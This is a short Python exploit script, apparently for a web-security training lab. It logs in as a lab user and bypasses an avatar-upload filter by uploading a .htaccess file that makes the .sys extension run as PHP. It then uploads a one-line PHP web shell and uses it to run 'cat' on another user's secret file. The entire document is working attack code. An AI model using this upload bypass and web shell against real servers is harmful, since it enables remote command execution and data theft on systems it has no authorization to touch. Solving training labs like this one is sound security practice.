import requests
import sys
import urllib3
import random,string
from requests_toolbelt import MultipartEncoder
from bs4 import BeautifulSoup
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies={'http':'http://127.0.0.1:8080','https':'http://127.0.0.1:8080'}

def get_csrf_token(s,url):
	r=s.get(url,verify=False,proxies=proxies)
	soup=BeautifulSoup(r.text,'html.parser')
	csrf=soup.find("input",{"name":"csrf"})['value']
	return csrf

def file_upload(s,url):
	login_url=url+'/login'
	csrf=get_csrf_token(s,login_url)
	data={'csrf':csrf,'username':'wiener','password':'peter'}
	r=s.post(login_url,data=data,verify=False,proxies=proxies)
	if 'Log out' in r.text:
		account_url=url+'/my-account'
		csrf=get_csrf_token(s,account_url)
		avatar_url=url+'/my-account/avatar'
		params={'avatar':('.htaccess','AddType application/x-httpd-php .sys','application/octet-stream'),'user':'wiener','csrf':csrf}
		boundary="------WebKitFormBoundary"+''.join(random.sample(string.ascii_letters+string.digits,16))
		m=MultipartEncoder(fields=params,boundary=boundary)
		headers={'Content-Type':m.content_type}
		response=s.post(avatar_url,data=m,headers=headers,verify=False,proxies=proxies)
		params1={'avatar':('sys.sys','<?php system($_REQUEST["cmd"]); ?>','application/octet-stream'),'user':'wiener','csrf':csrf}
		multi=MultipartEncoder(fields=params1,boundary=boundary)
		headers={'Content-Type':multi.content_type}
		r=s.post(avatar_url,data=multi,headers=headers,verify=False,proxies=proxies)
		print("[+] The following is the secret file")
		shell_url=url+'/files/avatars/sys.sys?cmd='+'cat /home/carlos/secret'
		res=s.get(shell_url,verify=False,proxies=proxies)
		print(res.text)
	else:
		print("[-] Login was not successful")
		sys.exit(-1)

if __name__ == "__main__":
	if len(sys.argv) != 2:
		print(f"[+] Usage python3 {sys.argv} https://vulnerablewebsite.com")
		sys.exit(-1)
	url=sys.argv[1].rstrip("/")
	s=requests.Session()
	file_upload(s,url)
